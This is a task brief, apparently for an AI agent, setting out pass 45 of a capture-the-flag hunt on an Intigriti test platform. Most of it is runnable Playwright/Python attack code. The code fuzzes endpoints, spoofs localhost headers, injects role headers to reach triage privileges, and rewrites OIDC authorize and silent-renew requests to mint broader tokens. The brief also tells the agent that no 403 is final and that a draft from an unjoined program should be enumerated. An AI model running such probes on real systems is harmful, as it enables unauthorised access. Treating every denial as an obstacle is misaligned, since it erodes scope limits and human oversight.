# Pass 45 — No Wall Is Final

**Target:** `FLAGPROJECT-MSH5B19R` on `app.pwn.intigriti.rocks` — €51,337.
**Branch:** `claude/jsonrpc-relay-resilience-yhzj9q`
**Predecessor:** Pass 44 surfaced three live leads and the VM dismissed all three.
**This pass is non-negotiable.** No 403 is closed. No "hardened" endpoint is final. Every wall has a way through — your job is to find it, not to log it and move on.

---

## Why pass 44 was lazy — and what it threw away

Pass 44 found three live signals and treated each as a stop:

1. **`/api/agents/submission-draft-gate/*` returned 403**, and the VM called it "role-denied, move on." That is a server telling you the endpoint EXISTS and IS LIVE. 403 is not 404. 403 is not catch-all HTML. 403 means "I know who you are, you just don't have the claim I want." That's an opening — not a dead end. Every verb, every header, every path variant is in scope until we know what the endpoint actually accepts.

2. **The mystery draft `b916a221-90a3-47de-9db7-239db89ed687` on `intigriti/testcrowdrecon`** — a draft we did not create, on a program we did not knowingly join. The VM called this "incidental." It isn't. It is **direct, observed proof that we have read access to a draft on a program we're not formally enrolled in.** That mechanism — whatever it is — might reach FLAGPROJECT. If it does, the entire 44-pass hunt collapses to one call. **Find the listing endpoint that produced this UUID and enumerate it.**

3. **"Only one `/connect/token` callsite"** means the SPA never mints tokens — the BFF does, server-side. The BFF holds a refresh_token for your session right now. The VM declared `/bff/*` "conclusively unexposed" after 33 one-shot probes. It never tried the single most important path: **force the BFF to request broader scopes by manipulating the login redirect.** That hasn't been tested once in 44 passes.

**Rule for this pass:** When a response is not what you want, ask "what is the server telling me, and what else can I ask it?" — never "this is closed." The flag is behind SOME door. Keep trying doors. If you run out of doors, sit down and derive what door should exist from the SPA's behavior.

---

## Hunt A — `submission-draft-gate`: exhaust the endpoint

### A1. Full verb × path × ID matrix on the known endpoint

```python
import asyncio, json
from playwright.async_api import async_playwright

VERBS = ['GET', 'POST', 'PUT', 'PATCH', 'DELETE', 'HEAD', 'OPTIONS']
METHOD_OVERRIDES = [None, 'GET', 'POST', 'DEBUG', 'TRACE']  # X-HTTP-Method-Override
DRAFT_IDS = [
    'b916a221-90a3-47de-9db7-239db89ed687',      # the mystery UUID we have
    'FLAGPROJECT-MSH5B19R',                       # the flag submission ID literally
    'flagproject-msh5b19r',                       # lower
    '00000000-0000-0000-0000-000000000000',       # nil UUID
    'ffffffff-ffff-ffff-ffff-ffffffffffff',       # max UUID
    '*', '%2A', '..', '../submissions', '.',      # path smuggling
    '1', '0', '-1',                                # numeric guesses
]
PATH_TEMPLATES = [
    '/api/agents/submission-draft-gate/drafts/{id}/review',
    '/api/agents/submission-draft-gate/drafts/{id}',
    '/api/agents/submission-draft-gate/reviews/{id}',
    '/api/agents/submission-draft-gate/reviews',
    '/api/agents/submission-draft-gate/drafts',
    '/api/agents/submission-draft-gate/submissions/{id}/review',
    '/api/agents/submission-draft-gate/submissions/{id}',
    '/api/agents/submission-draft-gate/companies/flagproject/drafts',
    '/api/agents/submission-draft-gate/companies/flagproject/drafts/{id}',
    '/api/agents/submission-draft-gate/companies/intigriti/drafts',
    '/api/agents/submission-draft-gate',
    '/api/agents/submission-draft-gate/',
    '/api/agents/drafts/{id}',
    '/api/agents/drafts',
    '/api/agents/reviews',
    '/api/agents/reviews/{id}',
]
CSRF_HEADERS = [None, {'X-CSRF-TOKEN': '1'}, {'X-CSRF-TOKEN': 'any'}, {'X-CSRF': '1'}]

async def main():
    async with async_playwright() as p:
        ctx = await p.chromium.launch_persistent_context(
            user_data_dir='/tmp/pw-45', headless=True, proxy=None)
        page = await ctx.new_page()
        await page.goto('https://app.pwn.intigriti.rocks/researcher/')
        # (Load saved session cookies from /home/ubuntu/intigriti-pwn-creds/ here.)

        hits = []
        for verb in VERBS:
            for override in METHOD_OVERRIDES:
                for tmpl in PATH_TEMPLATES:
                    for did in (DRAFT_IDS if '{id}' in tmpl else ['']):
                        path = tmpl.replace('{id}', did)
                        for csrf in CSRF_HEADERS:
                            headers = {}
                            if csrf: headers.update(csrf)
                            if override: headers['X-HTTP-Method-Override'] = override
                            headers['X-Intigriti-Username'] = 'treyky'
                            result = await page.evaluate("""
                                async (args) => {
                                    const [verb, path, headers] = args;
                                    const r = await fetch(path, {
                                        method: verb, headers, credentials: 'include'
                                    });
                                    const text = await r.text();
                                    return {
                                        status: r.status,
                                        len: text.length,
                                        head: text.slice(0, 500),
                                        hdrs: Object.fromEntries(r.headers)
                                    };
                                }
                            """, [verb, path, headers])
                            # Only non-catch-all, non-401, non-403 is interesting.
                            # BUT: changes in 403 bodies, Allow headers on OPTIONS, and
                            # response headers themselves are also signals.
                            if result['status'] not in (401, 403, 404) or 'allow' in result['hdrs']:
                                hits.append({
                                    'verb': verb, 'override': override, 'path': path,
                                    'csrf': csrf, **result
                                })
                                print(f"  HIT {verb} {override} {path} csrf={csrf}: "
                                      f"{result['status']} len={result['len']} "
                                      f"allow={result['hdrs'].get('allow','-')}")
                            await asyncio.sleep(2.5)  # rate cap

        with open('/tmp/pw-45-matrix.json', 'w') as f:
            json.dump(hits, f, indent=2)
        print(f"\nTOTAL HITS: {len(hits)}")
        await ctx.close()

asyncio.run(main())
```

### A2. Specifically look for — and do not stop until you find:

- **An `OPTIONS` response with an `Allow:` header** on any of these paths. That tells you what verbs the endpoint accepts. If `Allow: GET, POST, PUT, DELETE` appears on a path returning 403 to GET, try the OTHER verbs — they may not have the same role gate.
- **A 200 on any path/verb pair** — the thing we're looking for.
- **A 400 or 422 instead of 403** — means authorization PASSED and the request body or query was malformed. That's a win: it tells you the endpoint accepts your session, you just sent the wrong payload. Then you figure out the right payload.
- **A 500** — error leakage from the Nest.js backend. Nest's default error format reveals route handlers and sometimes stack traces.

### A3. If the full matrix returns only 403s / 404s, do NOT stop. Pivot:

- **Request with `Accept: application/json` vs `Accept: text/html` vs `Accept: */*`** — some backends serve different auth checks per content negotiation.
- **Request with `Content-Type: application/json` and a JSON body** on the GET endpoints — some frameworks accept body parameters on GET (wrong, but common).
- **Request with `X-Forwarded-For: 127.0.0.1`**, `X-Real-IP: 127.0.0.1`, `X-Original-IP: 127.0.0.1` — the ALB or ingress may trust localhost-origin requests.
- **Request with cookies rewritten to claim triage role** — see Hunt D.
- **Dump every Nest.js convention path** for the agents backend: `/api/agents/health`, `/api/agents/metrics`, `/api/agents/openapi.json`, `/api/agents/swagger-json`, `/api/agents/docs`, `/api/agents/docs-json`, `/api/agents/routes`, `/api/agents/_routes`, `/api/agents/__debug`, `/api/agents/graphql`, `/api/agents/_health`, `/api/agents/livez`, `/api/agents/readyz`.

---

## Hunt B — The mystery draft: how did we get it, and what else can we get?

The UUID `b916a221-90a3-47de-9db7-239db89ed687` for `intigriti/testcrowdrecon` **came from somewhere.** Pass 44 ran a probe but didn't log the exact endpoint. Find it.

### B1. Re-fetch the draft and trace the endpoint

```python
# Re-walk pass 44's exact steps with the browser's network recorder on.
# Every request whose RESPONSE contains 'b916a221' is a candidate for the listing endpoint.
responses_with_uuid = []
async def check_response(r):
    try:
        if r.ok:
            text = await r.text()
            if 'b916a221' in text or 'testcrowdrecon' in text:
                responses_with_uuid.append({
                    'url': r.url, 'method': r.request.method,
                    'status': r.status, 'preview': text[:2000]
                })
    except: pass

page.on('response', check_response)

# Navigate the SPA to pages that LIKELY list drafts
for route in ['/researcher/', '/researcher/submissions', '/researcher/submissions/drafts',
              '/researcher/drafts', '/researcher/dashboard', '/researcher/programs',
              '/researcher/account', '/researcher/profile', '/researcher/notifications']:
    try:
        await page.goto(f'https://app.pwn.intigriti.rocks{route}',
                        wait_until='networkidle', timeout=15000)
    except: pass
    await asyncio.sleep(2.5)

for r in responses_with_uuid:
    print(r['url'], r['status'])
    print(r['preview'][:800])
    print('---')
```

### B2. The listing endpoint is the opening — enumerate it

Once you have the URL that returned the UUID, enumerate with EVERY variation:

```python
# Replace LISTING_URL with the actual endpoint from B1
LISTING_URL = '/api/core/researcher/drafts'  # or whatever B1 revealed

VARIATIONS = [
    '',                                           # unfiltered baseline
    '?company=flagproject',
    '?companyHandle=flagproject',
    '?programHandle=challengeoclock',
    '?program=flagproject/challengeoclock',
    '?include=all',
    '?limit=1000',
    '?offset=0&limit=1000',
    '?page=0&pageSize=100',
    '?all=true',
    '?scope=all',
    '?visibility=public',
    '?status=submitted',
    '?status=triaged',
    '?submissionId=FLAGPROJECT-MSH5B19R',
    '?code=FLAGPROJECT-MSH5B19R',
    '?handle=flagproject',
]

for v in VARIATIONS:
    r = await page.evaluate(f"""
        async () => {{
            const r = await fetch('{LISTING_URL}{v}', {{credentials:'include',
                headers:{{'X-Intigriti-Username':'treyky'}}}});
            const t = await r.text();
            return {{status: r.status, len: t.length,
                     flagHit: t.includes('FLAGPROJECT') || t.includes('flagproject'),
                     body: t.slice(0, 3000)}};
        }}
    """)
    print(f"  {v}: {r['status']} len={r['len']} flag={r['flagHit']}")
    if r['flagHit']:
        print(f"    !!! FLAGPROJECT in response: {r['body']}")
    await asyncio.sleep(2.5)
```

### B3. The mirror move — use the SAME endpoint pattern on FLAGPROJECT directly

If testcrowdrecon's draft is reachable to us via some path, the EXACT same path with flagproject substituted might work:

```python
# If B1 revealed e.g. GET /api/core/public/programs/intigriti/testcrowdrecon/drafts
# then also try:
MIRROR_TARGETS = [
    '/api/core/public/programs/flagproject/challengeoclock/drafts',
    '/api/core/public/programs/flagproject/challengeoclock/drafts/FLAGPROJECT-MSH5B19R',
    '/api/core/public/programs/flagproject/challengeoclock/submissions',
    '/api/core/public/programs/flagproject/challengeoclock/submissions/MSH5B19R',
    '/api/core/researcher/programs/flagproject/challengeoclock/drafts',
    '/api/core/researcher/programs/flagproject/challengeoclock/submissions',
    '/api/core/researcher/programs/flagproject/challengeoclock/submissions/MSH5B19R',
    '/api/agents/submission-draft-gate/programs/flagproject/drafts',
    '/api/agents/submission-draft-gate/companies/flagproject/submissions',
    '/api/agents/submission-draft-gate/submissions/FLAGPROJECT-MSH5B19R',
    '/api/agents/submission-draft-gate/submissions/FLAGPROJECT-MSH5B19R/review',
    '/api/core/public/submissions/FLAGPROJECT-MSH5B19R',
    '/api/core/researcher/submissions/FLAGPROJECT-MSH5B19R',
]
# ...probe each...
```

### B4. Trace the draft's associations

```python
# What else is linked to b916a221? Try the same UUID in OTHER endpoint shapes.
for base in ['/api/core/researcher/drafts',
             '/api/core/researcher/submissions',
             '/api/core/researcher/reports',
             '/api/agents/drafts',
             '/api/communication/messages',
             '/api/communication/threads',
             '/api/core/researcher/messages']:
    for suffix in ['', '/messages', '/comments', '/attachments', '/activity',
                   '/metadata', '/review', '/triage', '/related']:
        url = f'{base}/b916a221-90a3-47de-9db7-239db89ed687{suffix}'
        r = await page.evaluate(f"async()=>{{const r=await fetch('{url}',{{credentials:'include'}}); return {{s:r.status,b:(await r.text()).slice(0,1000)}}}}")
        if r['s'] not in (401, 403, 404):
            print(f"  {url}: {r['s']}")
            print(f"    {r['b']}")
        await asyncio.sleep(2.5)
```

---

## Hunt C — BFF scope elevation (the attack never actually tried)

The BFF's OIDC client is `bff-init` with configured scopes `openid profile role eh_platform`. When the researcher clicks login, the BFF redirects the browser to `/connect/authorize?scope=openid+profile+role+eh_platform&...` at the IdP. The IdP consents to whatever `bff-init`'s stored config allows. **If `bff-init` was registered at the IdP with MORE allowed scopes than the BFF's config actually requests** — a very common misconfiguration — then overriding the scope param forces the IdP to issue a broader token.

### C1. Login redirect manipulation

```python
# Step 1: start a login and intercept the /connect/authorize redirect
responses = []
page.on('request', lambda req: responses.append(req.url) if 'authorize' in req.url else None)

await page.goto('https://app.pwn.intigriti.rocks/researcher/bff/login?returnUrl=/researcher/',
                wait_until='domcontentloaded', timeout=15000)
# The browser is now at the IdP login page — find the /connect/authorize URL that got us here
for u in responses:
    print('AUTH URL:', u)

# Step 2: parse the scope param from that URL — that's what bff-init requests by default
import urllib.parse
auth_url = next(u for u in responses if '/connect/authorize' in u)
params = urllib.parse.parse_qs(urllib.parse.urlparse(auth_url).query)
print('Default scopes:', params.get('scope'))
print('Default redirect_uri:', params.get('redirect_uri'))
print('Default client_id:', params.get('client_id'))
```

### C2. Try every expanded scope set

```python
# The authorize URL has state, nonce, code_challenge etc that need to be preserved.
# But the SCOPE param is what we're attacking.
AMBITIOUS_SCOPES = [
    'openid profile role eh_platform company_api',
    'openid profile role eh_platform company_external_api',
    'openid profile role eh_platform ai_agents_api',
    'openid profile role eh_platform user_api core_api company_api groups_api feature_api',
    'openid profile role eh_platform core_platform:read core_platform:write',
    'openid profile role eh_platform submission:read submission:write',
    'openid profile role eh_platform triage:read triage:write',
    'openid',  # minimal — see if it even accepts changes
    'openid email',  # unknown scope — see error
]

# Reconstruct the URL with the new scope and follow it.
base = auth_url.split('?')[0]
qs = urllib.parse.parse_qs(urllib.parse.urlparse(auth_url).query)
for scope in AMBITIOUS_SCOPES:
    qs['scope'] = [scope]
    new_url = base + '?' + urllib.parse.urlencode(qs, doseq=True)
    try:
        await page.goto(new_url, wait_until='domcontentloaded', timeout=15000)
        html = await page.content()
        print(f"\n  SCOPE={scope!r} -> {page.url}")
        print(f"    body head: {html[:500]}")
    except Exception as e:
        print(f"  SCOPE={scope!r} -> EXCEPTION {e}")
    await asyncio.sleep(2.5)

# Expected:
# - Error page with "invalid_scope" → bff-init cannot request that scope
# - Error page with "consent_required" → bff-init CAN request it but needs user consent
# - Login page (existing session → immediate redirect back with a token) → BINGO,
#   we just minted a broader token. Follow the callback, pick off the token.
```

### C3. Silent renewal with expanded scope

```python
# With the active session, try silent renew: /connect/authorize + prompt=none
# If it succeeds with any new scope, we have a direct path.
for scope in AMBITIOUS_SCOPES:
    qs2 = dict(qs)
    qs2['scope'] = [scope]
    qs2['prompt'] = ['none']
    silent_url = base + '?' + urllib.parse.urlencode(qs2, doseq=True)
    try:
        r = await page.evaluate(f"""
            async () => {{
                const r = await fetch('{silent_url}', {{credentials:'include',redirect:'manual'}});
                return {{status: r.status, location: r.headers.get('location'), body: (await r.text()).slice(0,1000)}};
            }}
        """)
        print(f"  SILENT scope={scope!r}: status={r['status']} loc={r['location']}")
        if r['location'] and 'code=' in (r['location'] or ''):
            print(f"    !!! CODE RETURNED: {r['location']}")
    except Exception as e:
        print(f"  SILENT scope={scope!r}: {e}")
    await asyncio.sleep(2.5)
```

### C4. If C2/C3 lights up — complete the mint

A `code=` in the callback means the IdP issued a code for the expanded scope. Follow the callback to `/researcher/signin-oidc?code=...&state=...`; BFF stores the token server-side. Then `/researcher/bff/user` reveals the token's claims. If `company_api` is in the claims — fetch the flag.

---

## Hunt D — Role claim manipulation

### D1. Inspect the session cookie

The session cookie's payload is server-signed, but the BFF may ALSO expose the claims via `/bff/user`. If `/bff/user` returns `role: 'RESEARCHER'` and the server trusts a header like `X-Forwarded-User-Role` or `X-Claim-Role`, injecting a different role gets us triage.

```python
# Dump the current session claims
claims = await page.evaluate("""async()=>{
    const r = await fetch('/researcher/bff/user',{credentials:'include'});
    return {s:r.status, b:await r.text()};
}""")
print('Current claims:', claims)

# Then for each role, try injecting it as a header and see if ANY endpoint behavior changes
ROLE_HEADERS = [
    ('X-Role', 'TRIAGE'), ('X-Role', 'SUPPORT'), ('X-Role', 'COMPANY'),
    ('X-User-Role', 'TRIAGE'), ('X-User-Role', 'ADMIN'),
    ('X-Claim-Role', 'TRIAGE'), ('X-Claim-Role', 'ADMIN'),
    ('X-Impersonate-Role', 'TRIAGE'),
    ('X-Original-Role', 'TRIAGE'),
    ('X-Forwarded-User-Role', 'TRIAGE'),
    ('X-Intigriti-Role', 'TRIAGE'),
    ('X-Intigriti-Impersonate', 'treyky-triage'),
    ('Role', 'TRIAGE'),
]
for hdr, val in ROLE_HEADERS:
    r = await page.evaluate(f"""
        async () => {{
            const r = await fetch('/api/agents/submission-draft-gate/drafts/b916a221-90a3-47de-9db7-239db89ed687/review',
                {{credentials:'include', headers: {{{hdr!r}: {val!r}, 'X-Intigriti-Username':'treyky'}}}});
            return {{s: r.status, b: (await r.text()).slice(0, 500)}};
        }}
    """)
    if r['s'] != 403:
        print(f"  {hdr}={val}: STATUS CHANGED to {r['s']}: {r['b']}")
    await asyncio.sleep(2.5)
```

### D2. Try accepting a role invite we may have

The pass-33 flow tried partial role invite acceptance. Check now if we have pending role grants:

```python
for path in ['/api/core/researcher/invitations', '/api/core/researcher/invites',
             '/api/core/researcher/role-invitations', '/api/core/invitations',
             '/researcher/bff/user']:
    r = await page.evaluate(f"async()=>{{const r=await fetch('{path}',{{credentials:'include'}}); return {{s:r.status,b:(await r.text()).slice(0,2000)}}}}")
    print(f"  {path}: {r['s']}")
    print(f"    {r['b'][:500]}")
    await asyncio.sleep(2.5)
```

---

## When you hit a wall — the non-negotiable rule

**You do not log "closed" and stop.** You stop and THINK:

1. What is the server telling me? (Status code, body, headers, timing differences.)
2. What assumption am I making? (About the endpoint's auth model, about the role check, about the request shape.)
3. What test would FALSIFY that assumption? (If I think it's role-gated, what would a role-gated endpoint do differently from a feature-flag-gated one?)
4. What would an insider do? (If I were a triage user, what endpoint would I hit? That endpoint exists.)
5. What's the next door? (Not "is this done" — "what is the NEXT thing to try that I haven't tried yet.")

You have 7 known categories to attack. If all of A, B, C, D produce nothing new, you still have:
- **E:** Nest.js agents backend route discovery (`/api/agents/openapi.json`, GraphQL introspection, path fuzzing with common dictionaries)
- **F:** `/api/communication/*` (never enumerated) — messaging between researchers and triage. If a submission's messages are addressable by submission ID, that may leak content.
- **G:** The researcher's own REST surface — `/api/core/researcher/submissions` with filter params we haven't tried, aggregate endpoints like `/stats`, `/leaderboard`, `/recent-activity`.
- **H:** CORS preflight with `Origin: null` or `Origin: https://evil` — some services relax auth for preflight.

**Budget: ~2 hours of continuous probing, rate capped at 1 req/2.5s so ≈2800 requests total.** Blow through every hunt. The flag is behind SOME door. Keep trying doors.

---

## Operational

- Branch: `claude/jsonrpc-relay-resilience-yhzj9q`
- Rate: 1 req / 2.5s minimum
- Headers: `X-Intigriti-Username: treyky` on all API requests
- Cookies: load the saved session from `/home/ubuntu/intigriti-pwn-creds/`
- Flag STRING → `/tmp/claude-0/.../scratchpad/flag.txt` ONLY, never into the repo
- Raw non-RUM AWS credentials → scratchpad only
- Everything else — endpoint maps, response bodies, discovery findings — commits to `vm-results/45-results.md`
- When done: paste results verbatim into chat. Include the FULL hunt-A matrix output, the FULL B1/B2 outputs, every C2/C3 response, and every D2 finding. We decide the next move from data, not summaries.

**Do not return with "closed." Return with the flag, or with the next door to try.**
